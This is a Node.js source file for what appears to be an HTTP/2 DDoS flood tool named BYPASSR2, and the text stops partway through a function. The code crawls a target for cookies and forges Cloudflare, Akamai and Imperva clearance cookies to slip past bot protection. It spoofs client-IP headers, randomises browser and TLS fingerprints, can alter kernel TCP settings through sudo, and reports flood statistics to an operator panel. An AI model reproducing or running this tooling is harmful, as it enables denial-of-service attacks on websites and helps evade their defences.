const net = require("net");
const http2 = require("http2");
const tls = require("tls");
const cluster = require("cluster");
const url = require("url");
const crypto = require("crypto");
const fs = require("fs");
const HPACK = require('hpack');
let colors;
try { colors = require("colors"); } catch (e) {
  const c = (code) => (str) => `\x1b[${code}m${str}\x1b[0m`;
  const fn = c(32); fn.enable = () => {}; fn.disable = () => {};
  fn.red = c(31); fn.green = c(32); fn.yellow = c(33); fn.blue = c(34);
  fn.cyan = c(36); fn.magenta = c(35); fn.gray = c(90); fn.grey = c(90);
  fn.white = c(37); fn.bold = c(1); fn.rainbow = (s) => s; fn.random = (s) => s;
  colors = fn;
}
const v8 = require("v8");
const os = require("os");
const { exec } = require('child_process');

// Function to get command line options
function get_option(flag) {
    const index = process.argv.indexOf(flag);
    return index !== -1 && index + 1 < process.argv.length ? process.argv[index + 1] : undefined;
}

// Parse command line options
const options = {
    bfm: get_option('--bfm') === 'true',
    cookie: get_option('--cookie') === 'true',
    manualCookie: get_option('--getcookie'),
    cache: get_option('--cache') === 'true',
    autoCookie: get_option('--auto-cookie') === 'true',
    debug: get_option('--debug') === 'true',
    fakebot: get_option('--fakebot') === 'true',
    ratelimit: parseInt(get_option('--ratelimit')) || 0,
    autoratelimit: get_option('--autoratelimit') === 'true',
    referrer: get_option('--Referrer') === 'true', // Add referrer option
    ua: get_option('--ua') || '',
    browser: (get_option('--browser') || '').toLowerCase(),
    headers: null
};

// Parse user-supplied headers (JSON string, JSON file path, or "Name: Value" lines)
(function loadCustomHeaders() {
    const raw = get_option('--headers');
    if (!raw) return;
    let parsed = null;
    try {
        const txt = raw.trim().startsWith('{') ? raw : fs.readFileSync(raw, 'utf8');
        parsed = JSON.parse(txt);
    } catch (e) {
        try {
            parsed = {};
            for (const line of raw.split(/\r?\n/)) {
                const i = line.indexOf(':');
                if (i > 0) parsed[line.slice(0, i).trim()] = line.slice(i + 1).trim();
            }
        } catch (e2) { parsed = null; }
    }
    if (parsed && typeof parsed === 'object') {
        const out = {};
        for (const [k, v] of Object.entries(parsed)) {
            if (v === undefined || v === null || v === '') continue;
            out[String(k).toLowerCase()] = String(v);
        }
        if (Object.keys(out).length) options.headers = out;
    }
})();

// Global default for auto rate limit (if enabled)
const AUTO_RATE_LIMIT_DEFAULT = 100;
const AUTO_RATE_LIMIT_MIN = 10;
const AUTO_RATE_LIMIT_DECREASE = 0.8; // Decrease by 20% on error
const AUTO_RATE_LIMIT_INCREASE = 1.1; // Increase by 10% on success

// เพิ่มการกำหนดค่าสำหรับ auto restart เมื่อ RAM ใช้เยอะเกินไป
const MAX_RAM_PERCENTAGE = 95; // เปอร์เซ็นต์สูงสุดของ RAM ที่ยอมให้ใช้
const RESTART_DELAY = 1000; // ระยะเวลารอก่อน restart (มิลลิวินาที)

// Add a global variable to store fetched cookies
let targetCookies = '';

// Global error counter to track cache-related errors
let cacheErrorCount = 0;
const MAX_CACHE_ERRORS = 100;

// Batas waktu crawl cookie (ms). Crawl berjalan sebelum worker fork, jadi ia
// memakan durasi serangan kalau dibiarkan tanpa batas.
const COOKIE_BUDGET_MS = parseInt(process.env.COOKIE_BUDGET_MS || "4000", 10) || 4000;

// Function to track cache errors and disable cache if too many errors occur
function trackCacheError(error) {
    cacheErrorCount++;
    console.log(`\x1b[31m[ERROR]\x1b[0m Cache error ${cacheErrorCount}/${MAX_CACHE_ERRORS}: ${error.message}`);
    
    // Disable cache option if too many errors
    if (cacheErrorCount >= MAX_CACHE_ERRORS && options.cache) {
        console.log(`\x1b[33m[WARNING]\x1b[0m Too many cache errors, disabling cache option`);
        options.cache = false;
    }
}

// Add a function to simulate JavaScript cookie protection
function simulateJavaScriptCookies(hostname, responseBody) {
    // Default cookie set
    let simulatedCookies = [];
    
    // Check for common protection systems
    const isCloudflare = responseBody.includes('cloudflare') || 
                        responseBody.includes('cf-browser-verification') ||
                        responseBody.includes('cf_clearance') ||
                        responseBody.includes('cf-please-wait');
                        
    const isAkamai = responseBody.includes('akamai') ||
                    responseBody.includes('ak-challenge') ||
                    responseBody.includes('_abck=');
                    
    const isImperva = responseBody.includes('incapsula') || 
                      responseBody.includes('visid_incap_') ||
                      responseBody.includes('nlbi_');
    
    const isRecaptcha = responseBody.includes('recaptcha') || responseBody.includes('g-recaptcha');
    
    // Generate domain format for cookies
    const domainParts = hostname.split('.');
    let domain = hostname;
    if (domainParts.length > 2) {
        // Convert subdomain.example.com to .example.com for cookie domain
        domain = '.' + domainParts.slice(-2).join('.');
    }
    
    // Generate timestamp cookie values
    const now = Date.now();
    const expiry = now + 86400000; // 24 hours
    
    // Simulate Cloudflare cookies if detected
    if (isCloudflare) {
        console.log(`\x1b[36m[INFO]\x1b[0m Cloudflare protection detected, simulating cf_clearance cookie`);
        const cfClearance = `cf_clearance=${randstr(32)}-${Math.floor(now/1000)}-0-1-${randstr(8)}`;
        simulatedCookies.push(cfClearance);
        
        // Additional Cloudflare cookies often set
        simulatedCookies.push(`cf_chl_2=${randstr(10)}`);
        simulatedCookies.push(`cf_chl_prog=x${Math.floor(Math.random() * 19) + 1}`);
    }
    
    // Simulate Akamai cookies if detected
    if (isAkamai) {
        console.log(`\x1b[36m[INFO]\x1b[0m Akamai protection detected, simulating bot detection cookies`);
        simulatedCookies.push(`_abck=${randstr(86)}~0~${randstr(40)}~${randstr(26)}`);
        simulatedCookies.push(`bm_sz=${randstr(64)}~${expiry}`);
    }
    
    // Simulate Imperva/Incapsula cookies if detected
    if (isImperva) {
        console.log(`\x1b[36m[INFO]\x1b[0m Imperva/Incapsula protection detected, simulating cookies`);
        simulatedCookies.push(`visid_incap_${Math.floor(100000 + Math.random() * 999999)}=${randstr(48)}`);
        simulatedCookies.push(`incap_ses_${Math.floor(100 + Math.random() * 999)}_${Math.floor(100000 + Math.random() * 999999)}=${randstr(48)}`);
        simulatedCookies.push(`nlbi_${Math.floor(100000 + Math.random() * 999999)}=${randstr(32)}`);
    }
    
    // Common session cookies
    simulatedCookies.push(`session=${randstr(32)}`);
    simulatedCookies.push(`sessid=${randstr(16)}`);
    
    // Check for specific cookie patterns in the page
    const cookiePatterns = [
        { regex: /document\.cookie\s*=\s*["']([^=]+)=/g, group: 1 },
        { regex: /setCookie\(\s*["']([^"']+)["']/g, group: 1 },
        { regex: /cookie\s*:\s*["']([^"']+)["']/g, group: 1 }
    ];
    
    for (const pattern of cookiePatterns) {
        let match;
        while ((match = pattern.regex.exec(responseBody)) !== null) {
            if (match[pattern.group]) {
                const cookieName = match[pattern.group].trim();
                if (cookieName && cookieName.length > 1 && cookieName.length < 50) {
                    console.log(`\x1b[36m[INFO]\x1b[0m Detected cookie pattern: ${cookieName}`);
                    simulatedCookies.push(`${cookieName}=${randstr(32)}`);
                }
            }
        }
    }
    
    return simulatedCookies;
}

// Function to read cookie from file based on target hostname
function getCookieFromFile(targetUrl) {
    try {
        const parsedUrl = url.parse(targetUrl);
        const hostname = parsedUrl.hostname;
        
        // Create filename in the same format as getcookie.js
        const filename = hostname.replace(/[^a-zA-Z0-9.-]/g, '_') + '.cookie';
        
        // Check if file exists
        if (!fs.existsSync(filename)) {
            console.log(`\x1b[33m[WARNING]\x1b[0m Cookie file ${filename} not found.`);
            return '';
        }
        
        // Read and return cookie content
        const cookieContent = fs.readFileSync(filename, 'utf8');
        console.log(`\x1b[32m[SUCCESS]\x1b[0m Loaded cookies from file: ${filename}`);
        return cookieContent.trim();
    } catch (error) {
        console.log(`\x1b[31m[ERROR]\x1b[0m Failed to read cookie file: ${error.message}`);
        return '';
    }
}

// Modify the fetchCookiesFromTarget function to include simulated cookies and handle manual cookies
function fetchCookiesFromTarget(targetUrl) {
    return new Promise(async (resolve, reject) => {
        // Check if manual cookie was provided
        if (options.manualCookie) {
            console.log(`\x1b[32m[SUCCESS]\x1b[0m Using manually provided cookies: ${options.manualCookie.substring(0, 50)}${options.manualCookie.length > 50 ? '...' : ''}`);
            return resolve(options.manualCookie);
        }
        
        const parsedUrl = url.parse(targetUrl);
        const httpModule = parsedUrl.protocol === 'https:' ? require('https') : require('http');
        const zlib = require('zlib');
        
        // Browser profiles for different attempts
        const browserProfiles = [
            {
                name: 'Chrome',
                headers: {
                    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36',
                    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
                    'Accept-Language': 'en-US,en;q=0.9',
                    'Accept-Encoding': 'gzip, deflate, br, zstd',
                    'Connection': 'keep-alive',
                    'Sec-Ch-Ua': '"Not A(Brand";v="8", "Chromium";v="150", "Google Chrome";v="150"',
                    'Sec-Ch-Ua-Mobile': '?0',
                    'Sec-Ch-Ua-Platform': '"Windows"',
                    'Sec-Fetch-Dest': 'document',
                    'Sec-Fetch-Mode': 'navigate',
                    'Sec-Fetch-Site': 'none',
                    'Sec-Fetch-User': '?1',
                    'Upgrade-Insecure-Requests': '1',
                    'Cache-Control': 'max-age=0'
                }
            },
            {
                name: 'Firefox',
                headers: {
                    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:123.0) Gecko/20100101 Firefox/123.0',
                    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8',
                    'Accept-Language': 'en-US,en;q=0.5',
                    'Accept-Encoding': 'gzip, deflate, br',
                    'Connection': 'keep-alive',
                    'Upgrade-Insecure-Requests': '1',
                    'Sec-Fetch-Dest': 'document',
                    'Sec-Fetch-Mode': 'navigate', 
                    'Sec-Fetch-Site': 'none',
                    'Sec-Fetch-User': '?1',
                    'Pragma': 'no-cache',
                    'Cache-Control': 'no-cache',
                    'TE': 'trailers'
                }
            },
            {
                name: 'Mobile Chrome',
                headers: {
                    'User-Agent': 'Mozilla/5.0 (Linux; Android 13; SM-S908B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/112.0.0.0 Mobile Safari/537.36',
                    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
                    'Accept-Language': 'en-US,en;q=0.9',
                    'Accept-Encoding': 'gzip, deflate, br, zstd',
                    'Connection': 'keep-alive',
                    'Sec-Ch-Ua': '"Not A(Brand";v="8", "Chromium";v="150", "Google Chrome";v="150"',
                    'Sec-Ch-Ua-Mobile': '?1',
                    'Sec-Ch-Ua-Platform': '"Android"',
                    'Sec-Fetch-Dest': 'document',
                    'Sec-Fetch-Mode': 'navigate',
                    'Sec-Fetch-Site': 'none',
                    'Sec-Fetch-User': '?1',
                    'Upgrade-Insecure-Requests': '1'
                }
            },
            {
                name: 'Edge',
                headers: {
                    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36 Edg/150.0.0.0',
                    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
                    'Accept-Language': 'en-US,en;q=0.9',
                    'Accept-Encoding': 'gzip, deflate, br, zstd',
                    'Connection': 'keep-alive',
                    'Sec-Ch-Ua': '"Not A(Brand";v="8", "Chromium";v="150", "Microsoft Edge";v="150"',
                    'Sec-Ch-Ua-Mobile': '?0',
                    'Sec-Ch-Ua-Platform': '"Windows"',
                    'Sec-Fetch-Dest': 'document',
                    'Sec-Fetch-Mode': 'navigate',
                    'Sec-Fetch-Site': 'none',
                    'Sec-Fetch-User': '?1',
                    'Upgrade-Insecure-Requests': '1',
                    'Cache-Control': 'max-age=0'
                }
            }
        ];

        // Paths to try if the main URL doesn't yield cookies
        const pathsToTry = [
            '/',
            '/home',
            '/index.html',
            '/index.php',
            '/login',
            '/dashboard',
            '/en',
            '/id',
            '/api',
            '/api/v1'
        ];

        let allCookies = [];
        let cookiesFound = false;
        let jsDetected = false;
        let pageContent = '';
        
        // Helper function to make the request
        const makeRequest = async (options, browser, path = null) => {
            return new Promise((resolveRequest) => {
                console.log(`\x1b[36m[INFO]\x1b[0m Trying to fetch cookies with ${browser} browser profile${path ? ' on path ' + path : ''}...`);
                
                const req = httpModule.request(options, (res) => {
                    // Handle redirects
                    if (res.statusCode >= 300 && res.statusCode < 400 && res.headers.location) {
                        console.log(`\x1b[36m[INFO]\x1b[0m Following redirect to ${res.headers.location}`);
                        
                        // Save any cookies from the redirect response
                        if (res.headers['set-cookie']) {
                            const newCookies = res.headers['set-cookie'].map(cookie => cookie.split(';')[0]);
                            allCookies.push(...newCookies);
                            cookiesFound = true;
                        }
                        
                        // Parse the redirect URL
                        let redirectUrl = res.headers.location;
                        if (!redirectUrl.startsWith('http')) {
                            // Handle relative URLs
                            redirectUrl = url.resolve(targetUrl, redirectUrl);
                        }
                        
                        // Create new options for the redirected URL
                        const redirectParsedUrl = url.parse(redirectUrl);
                        const redirectOptions = {
                            hostname: redirectParsedUrl.hostname,
                            port: redirectParsedUrl.port || (redirectParsedUrl.protocol === 'https:' ? 443 : 80),
                            path: redirectParsedUrl.path || '/',
                            method: 'GET',
                            headers: options.headers,
                            rejectUnauthorized: false,
                            timeout: 8000
                        };
                        
                        // Follow the redirect
                        makeRequest(redirectOptions, browser)
                            .then(redirectCookies => {
                                resolveRequest(redirectCookies);
                            });
                        return;
                    }
                    
                    let responseBody = '';
                    let chunks = [];
                    
                    // Handle compressed responses
                    let stream = res;
                    const encoding = res.headers['content-encoding'];
                    if (encoding === 'gzip') {
                        stream = res.pipe(zlib.createGunzip());
                    } else if (encoding === 'deflate') {
                        stream = res.pipe(zlib.createInflate());
                    } else if (encoding === 'br') {
                        stream = res.pipe(zlib.createBrotliDecompress());
                    } else if (encoding === 'zstd') {
                        stream = res.pipe(zlib.createZstdDecompress());
                    }
                    
                    stream.on('data', (chunk) => {
                        chunks.push(chunk);
                    });
                    
                    stream.on('end', () => {
                        responseBody = Buffer.concat(chunks).toString();
                        pageContent = responseBody; // Save for later analysis
                        
                        // Check for cookies in the response headers
                        if (res.headers['set-cookie']) {
                            const newCookies = res.headers['set-cookie'].map(cookie => cookie.split(';')[0]);
                            allCookies.push(...newCookies);
                            cookiesFound = true;
                            console.log(`\x1b[32m[SUCCESS]\x1b[0m Found ${newCookies.length} cookies with ${browser}${path ? ' on path ' + path : ''}`);
                        }
                        
                        // Check for JavaScript or meta refreshes that might set cookies - only log once
                        if (!jsDetected && (responseBody.includes('document.cookie') || 
                            responseBody.includes('setCookie') || 
                            responseBody.includes('meta http-equiv="refresh"'))) {
                            jsDetected = true;
                            console.log(`\x1b[33m[INFO]\x1b[0m JavaScript cookie setting detected - will simulate common patterns`);
                        }
                        
                        resolveRequest(allCookies);
                    });
                });
                
                req.on('error', (error) => {
                    console.log(`\x1b[31m[ERROR]\x1b[0m Failed with ${browser}: ${error.message}`);
                    resolveRequest(allCookies);
                });
                
                req.setTimeout(8000, () => {
                    req.destroy();
                    console.log(`\x1b[31m[ERROR]\x1b[0m Request with ${browser} timed out`);
                    resolveRequest(allCookies);
                });
                
                req.end();
            });
        };
        
        // [BUDGET] Crawl cookie tidak boleh memakan durasi serangan. Sebelum ini,
// target tanpa Set-Cookie (mayoritas endpoint flood) membuat 4 profil × 11 path
// @8s timeout berjalan berurutan — serangan 14s habis sebelum satu worker pun
// fork. Batas keras: COOKIE_BUDGET_MS (default 4000, bisa di-override env).
        const cookieDeadline = Date.now() + COOKIE_BUDGET_MS;
        const budgetLeft = () => Date.now() < cookieDeadline;

// Try each browser profile
        for (const profile of browserProfiles) {
            if (cookiesFound || !budgetLeft()) break; // Stop if we already found cookies
            
            const options = {
                hostname: parsedUrl.hostname,
                port: parsedUrl.port || (parsedUrl.protocol === 'https:' ? 443 : 80),
                path: parsedUrl.path || '/',
                method: 'GET',
                headers: profile.headers,
                rejectUnauthorized: false, // Accept self-signed certificates
                timeout: Math.max(500, Math.min(8000, cookieDeadline - Date.now()))
            };
            
            // Try main URL with this browser profile
            await makeRequest(options, profile.name);
            
            // If no cookies found, try additional paths
            if (!cookiesFound) {
                for (const path of pathsToTry) {
                    if (!budgetLeft()) break;
                    options.path = path;
                    await makeRequest(options, profile.name, path);
                    if (cookiesFound) break;
                }
            }
        }
        if (!budgetLeft() && !cookiesFound) {
            console.log(`\x1b[33m[WARNING]\x1b[0m Cookie crawl dihentikan: budget ${COOKIE_BUDGET_MS}ms habis, lanjut serangan tanpa cookie`);
        }
        
        // Simulate JavaScript cookies if needed
        if (jsDetected || !cookiesFound) {
            console.log(`\x1b[36m[INFO]\x1b[0m Simulating JavaScript-based cookies for ${parsedUrl.hostname}`);
            const simulatedCookies = simulateJavaScriptCookies(parsedUrl.hostname, pageContent);
            allCookies.push(...simulatedCookies);
        }
        
        // Remove duplicates and join cookies
        const uniqueCookies = [...new Set(allCookies)];
        const cookieString = uniqueCookies.join('; ');
        
        if (cookieString) {
            console.log(`\x1b[32m[SUCCESS]\x1b[0m Collected ${uniqueCookies.length} unique cookies from target`);
        } else {
            console.log(`\x1b[33m[WARNING]\x1b[0m No cookies found from target after all attempts`);
            console.log(`\x1b[36m[INFO]\x1b[0m Try using the --manual-cookie option to specify cookies directly`);
        }
        
        resolve(cookieString);
    });
}

// TCP Changes Server function to optimize network performance
function TCP_CHANGES_SERVER() {
    if (process.env.BYPASSR2_SYSCTL !== '1') return;
    const congestionControlOptions = ['bbr', 'cubic'];
    const sackOptions = ['1', '0'];
    const windowScalingOptions = ['1', '0'];
    const timestampsOptions = ['1', '0'];
    const selectiveAckOptions = ['1', '0'];
    const tcpFastOpenOptions = ['3', '2', '1', '0'];

    const congestionControl = congestionControlOptions[Math.floor(Math.random() * congestionControlOptions.length)];
    const sack = sackOptions[Math.floor(Math.random() * sackOptions.length)];
    const windowScaling = windowScalingOptions[Math.floor(Math.random() * windowScalingOptions.length)];
    const timestamps = timestampsOptions[Math.floor(Math.random() * timestampsOptions.length)];
    const selectiveAck = selectiveAckOptions[Math.floor(Math.random() * selectiveAckOptions.length)];
    const tcpFastOpen = tcpFastOpenOptions[Math.floor(Math.random() * tcpFastOpenOptions.length)];

    const command = `sudo sysctl -w net.ipv4.tcp_congestion_control=${congestionControl} \
net.ipv4.tcp_sack=${sack} \
net.ipv4.tcp_window_scaling=${windowScaling} \
net.ipv4.tcp_timestamps=${timestamps} \
net.ipv4.tcp_sack=${selectiveAck} \
net.ipv4.tcp_fastopen=${tcpFastOpen}`;

    exec(command, (error, stdout, stderr) => {
        if (error) {
            console.log(`\x1b[31m[ERROR]\x1b[0m Failed to change TCP parameters. Root access may be required.`);
        } else {
            console.log(`\x1b[32m[SUCCESS]\x1b[0m TCP parameters changed successfully:`);
            console.log(`\x1b[36m[TCP]\x1b[0m Congestion Control: ${congestionControl}`);
            console.log(`\x1b[36m[TCP]\x1b[0m SACK: ${sack}`);
            console.log(`\x1b[36m[TCP]\x1b[0m Window Scaling: ${windowScaling}`);
            console.log(`\x1b[36m[TCP]\x1b[0m Timestamps: ${timestamps}`);
            console.log(`\x1b[36m[TCP]\x1b[0m Selective ACK: ${selectiveAck}`);
            console.log(`\x1b[36m[TCP]\x1b[0m Fast Open: ${tcpFastOpen}`);
        }
    });
}

// Stats tracking object to monitor attack progress
const stats = {
  errors: 0,
  statusCodes: {},
  statusCodesLastUpdate: {},
  statusCodesPerSecond: {},
  startTime: Date.now(),
  lastUpdate: Date.now(),
  proxiesRemoved: 0,
  rateLimitedProxies: 0,
  retryWaitingProxies: 0,
  avgAutoRateLimit: 0, // Add average auto rate limit stat
  totalRetryAfters: 0 // Track total number of retry-afters received
};

// Function to print stats periodically
function printStats(isFinal = false) {
  const runtime = Math.round((Date.now() - stats.startTime) / 1000);
  const now = Date.now();
  const timeSinceLastUpdate = now - stats.lastUpdate;
  
  // Calculate status codes per second
  Object.keys(stats.statusCodes).forEach(code => {
    const current = stats.statusCodes[code];
    const previous = stats.statusCodesLastUpdate[code] || 0;
    stats.statusCodesPerSecond[code] = Math.round((current - previous) / (timeSinceLastUpdate / 1000));
    stats.statusCodesLastUpdate[code] = current;
  });
  
  // Calculate rate-limited and retry-waiting proxies
  stats.rateLimitedProxies = 0;
  stats.retryWaitingProxies = 0;
  
  // Calculate average auto rate limit
  let totalAutoRateLimit = 0;
  let autoRateLimitCount = 0;
  
  Object.keys(proxyStats).forEach(proxyIP => {
    if (isProxyRateLimited(proxyIP)) stats.rateLimitedProxies++;
    if (isProxyInRetryWait(proxyIP)) stats.retryWaitingProxies++;
    
    // Calculate auto rate limit average
    if (options.autoratelimit) {
      totalAutoRateLimit += proxyStats[proxyIP].autoRateLimit;
      autoRateLimitCount++;
    }
  });
  
  if (autoRateLimitCount > 0) {
    stats.avgAutoRateLimit = Math.round(totalAutoRateLimit / autoRateLimitCount);
  }
  
  stats.lastUpdate = now;
  
  console.clear();
  console.log('Target: '+process.argv[2]);
  console.log('Time: '+process.argv[3] + ' / Runtime: ' + runtime + 's');
  console.log('Rate: '+process.argv[4]);
  console.log('Thread(s): '+process.argv[5]);
  console.log(`ProxyFile: ${args.proxyFile} | Total: ${proxies.length}`);
  console.log(`Errors: ${stats.errors}`);
  
  if (options.ratelimit) {
    console.log(`Rate Limited Proxies: ${stats.rateLimitedProxies}`);
  } else if (options.autoratelimit) {
    console.log(`Auto Rate Limited Proxies: ${stats.rateLimitedProxies} (Avg Limit: ${stats.avgAutoRateLimit})`);
  }
  
  console.log(`Retry-After: ${stats.retryWaitingProxies} proxies waiting (Total received: ${stats.totalRetryAfters})`);
  if (process.env.FLOODER_DEBUG) console.log(`[dbg-agg] err=${JSON.stringify(global.__errAgg || {})}`);

  if (Object.keys(stats.statusCodes).length > 0) {
    console.log(`Status Codes (total/per sec):`);
    Object.keys(stats.statusCodes).sort().forEach(code => {
      let color = "\x1b[37m"; // Default white
      if (code.startsWith("2")) color = "\x1b[32m"; // Green for 2xx
      if (code.startsWith("3")) color = "\x1b[33m"; // Yellow for 3xx
      if (code.startsWith("4")) color = "\x1b[31m"; // Red for 4xx
      if (code.startsWith("5")) color = "\x1b[35m"; // Magenta for 5xx
      
      const total = stats.statusCodes[code];
      const perSecond = stats.statusCodesPerSecond[code] || 0;
      console.log(`  ${color}${code}\x1b[0m: ${total} (${perSecond}/s)`);
    });
  } else {
    console.log(`No responses received yet`);
  }

  // [STAT-KANONIK] Baris di atas berguna untuk manusia, tapi api.js tidak
  // mengenalinya: regex-nya menuntut `sent=`, `200=`, `conns=` dalam satu
  // baris. Tanpa baris di bawah, ok200 untuk BYPASSR2 selalu 0 di /api/live
  // dan panel admin menampilkan nol request walau flood-nya jalan.
  //
  // Sumber angka: master meng-agregasi statusCodes dari tiap worker lewat
  // cluster message, jadi di sini sudah kumulatif seluruh worker.
  //   sent  = respons diterima + error koneksi. Tidak ada counter kirim
  //           terpisah; setiap request yang tidak menghasilkan respons
  //           berakhir di stats.errors.
  //   conns = 0, koneksi tidak dilacak di jalur ini.
  let _read = 0, _ok = 0, _blk = 0;
  for (const code of Object.keys(stats.statusCodes)) {
    const n = stats.statusCodes[code];
    _read += n;
    if (code === "200") _ok += n;
    if (code.startsWith("4") || code.startsWith("5")) _blk += n;
  }
  const _sent = _read + stats.errors;
  const _pct = _read > 0 ? Math.round(_ok * 100 / _read) : 0;
  // rps = delta sent / delta waktu antar-panggilan, bukan rata-rata kumulatif:
  // panel mengharapkan laju sesaat supaya operator bisa melihat banjirnya turun.
  const _dt = (now - (_canonPrevTs || now)) / 1000;
  let _rps = _dt > 0 ? Math.round((_sent - (_canonPrevSent || 0)) / _dt) : 0;
  _canonPrevTs = now;
  _canonPrevSent = _sent;
  if (_rps > 0) _canonLastRps = _rps;
  // [DONE] Panggilan terakhir dilakukan SETELAH worker dimatikan, jadi delta
  // detik itu selalu 0 — panel lalu menampilkan rps=0 tepat setelah serangan
  // selesai. Pakai laju nyata terakhir yang terukur.
  if (isFinal) _rps = _canonLastRps;
  console.log(`[${runtime}s] sent=${_sent} rps=${_rps} read=${_read} 200=${_ok} (${_pct}%) blk=${_blk} tmo=${stats.errors} conns=0`);
}

let _canonPrevTs = 0;
let _canonPrevSent = 0;
let _canonLastRps = 0;

function randstr(length) {
   const characters =
     "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789";
   let result = "";
   const charactersLength = characters.length;
   for (let i = 0; i < length; i++) {
     result += characters.charAt(Math.floor(Math.random() * charactersLength));
   }
   return result;
 }

const accept_header = [
   'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,image/svg+xml,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
   'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
   'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8',
   'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,*/*;q=0.8',
   'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8'
];

// Update the browsers array to remove specific browsers
const browsers = ["chrome", "firefox" , "Mobile Chrome" , "Edge"]; // Removed: "safari", "brave", "mobile", "opera", "operagx"

// Tracking variable to ensure 50/50 split between Firefox and Chrome
let lastBrowserWasFirefox = false;

const getRandomBrowser = () => {
    // Toggle between Firefox and Chrome to ensure perfect 50/50 split
    // lastBrowserWasFirefox = !lastBrowserWasFirefox;
    // return lastBrowserWasFirefox ? "firefox" : "chrome" : "Mobile Chrome" : "Edge";
    return browsers[Math.floor(Math.random() * browsers.length)]; // Matikan jika hanya ingin dua browser from Mrcyberteam
};

function generateRandomString(minLength, maxLength) {
    const characters = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789'; 
    const length = Math.floor(Math.random() * (maxLength - minLength + 1)) + minLength;
    return Array.from({ length }, () => characters.charAt(Math.floor(Math.random() * characters.length))).join('');
}

function randstra(length) {
    const characters = "0123456789";
    let result = "";
    const charactersLength = characters.length;
    for (let i = 0; i < length; i++) {
        result += characters.charAt(Math.floor(Math.random() * charactersLength));
    }
    return result;
}

// Random TLS session ticket flag (old code used a fixed value derived from
// plugins.count, which is identical on every connection -> a CF fingerprint).
function tlsConn_ticketOpt() {
  const mode = process.env.FLOODER_SESSION_TICKET || 'random';
  if (mode === 'on') return { sessionTicket: true };
  if (mode === 'off') return { sessionTicket: false };
  return { sessionTicket: Math.random() < 0.8 };
}

function generateLegitIP() {
    const asnData = [
        { asn: "AS15169", country: "US", ip: "8.8.8." },
        { asn: "AS8075", country: "US", ip: "13.107.21." },
        { asn: "AS14061", country: "SG", ip: "104.18.32." },
        { asn: "AS13335", country: "NL", ip: "162.158.78." },
        { asn: "AS16509", country: "DE", ip: "3.120.0." },
        { asn: "AS14618", country: "JP", ip: "52.192.0." }
    ];

    const data = asnData[Math.floor(Math.random() * asnData.length)];
    return `${data.ip}${Math.floor(Math.random() * 255)}`;
}

// Function to generate alternative IP headers that are less likely to be detected
function generateAlternativeIPHeaders() {
    const headers = {};
    
    // Use probability to randomly include some but not all headers
    // This makes the request pattern less predictable
    if (Math.random() < 0.5) headers["cdn-loop"] = `${generateLegitIP()}:${randstra(5)}`;
    if (Math.random() < 0.4) headers["true-client-ip"] = generateLegitIP();
    if (Math.random() < 0.5) headers["via"] = `1.1 ${generateLegitIP()}`;
    if (Math.random() < 0.6) headers["request-context"] = `appId=${randstr(8)};ip=${generateLegitIP()}`;
    if (Math.random() < 0.4) headers["x-edge-ip"] = generateLegitIP();
    if (Math.random() < 0.3) headers["x-coming-from"] = generateLegitIP();
    if (Math.random() < 0.4) headers["akamai-client-ip"] = generateLegitIP();
    if (Math.random() < 0.4) headers["x-forwarded-proto"] = "https";
    
    // Include at least one header if all randomization failed
    if (Object.keys(headers).length === 0) {
        headers["cdn-loop"] = `${generateLegitIP()}:${randstra(5)}`;
    }
    
    return headers;
}

// Debug headers storage - maintain only one entry per statusCode
let debugHeadersStorage = {
    '200': null,
    '403': null,
    '429': null
};

// Create debug header filenames
const debugFilenames = {
    '200': '200.txt',
    '403': '403.txt',
    '429': '429.txt'
}

// Function to save headers to debug files
function saveDebugHeaders(statusCode, headers, targetUrl) {
    if (!options.debug) return; // Only save if debug option is enabled
    
    // Only supported status codes
    if (statusCode !== '200' && statusCode !== '403') return;
    
    // Only save once per status code
    if (debugHeadersStorage[statusCode] !== null) return;
    
    try {
        // Format the headers nicely for saving
        const timestamp = new Date().toISOString();
        const formattedHeaders = {};
        
        // Extract and normalize headers for saving
        Object.keys(headers).forEach(key => {
            // Skip http2 pseudo headers
            if (!key.startsWith(':')) {
                formattedHeaders[key] = headers[key];
            }
        });
        
        // Create content to save
        let content = `===== DEBUG HEADERS FOR STATUS ${statusCode} =====\n`;
        content += `URL: ${targetUrl}\n`;
        content += `Timestamp: ${timestamp}\n`;
        content += `\n--- Headers ---\n`;
        
        // Add each header
        Object.keys(formattedHeaders).sort().forEach(key => {
            content += `${key}: ${formattedHeaders[key]}\n`;
        });
        
        // Add alternative IP headers specifically
        content += `\n--- Alternative IP Headers Used ---\n`;
        const ipHeaderNames = ["cdn-loop", "true-client-ip", "via", "request-context", "x-edge-ip", "x-coming-from", "akamai-client-ip"];
        ipHeaderNames.forEach(name => {
            if (formattedHeaders[name]) {
                content += `${name}: ${formattedHeaders[name]}\n`;
            }
        });
        
        // Save to file
        fs.writeFileSync(debugFilenames[statusCode], content);
        console.log(`\x1b[32m[DEBUG]\x1b[0m Saved headers that resulted in status ${statusCode} to ${debugFilenames[statusCode]}`);
        
        // Mark as saved
        debugHeadersStorage[statusCode] = true;
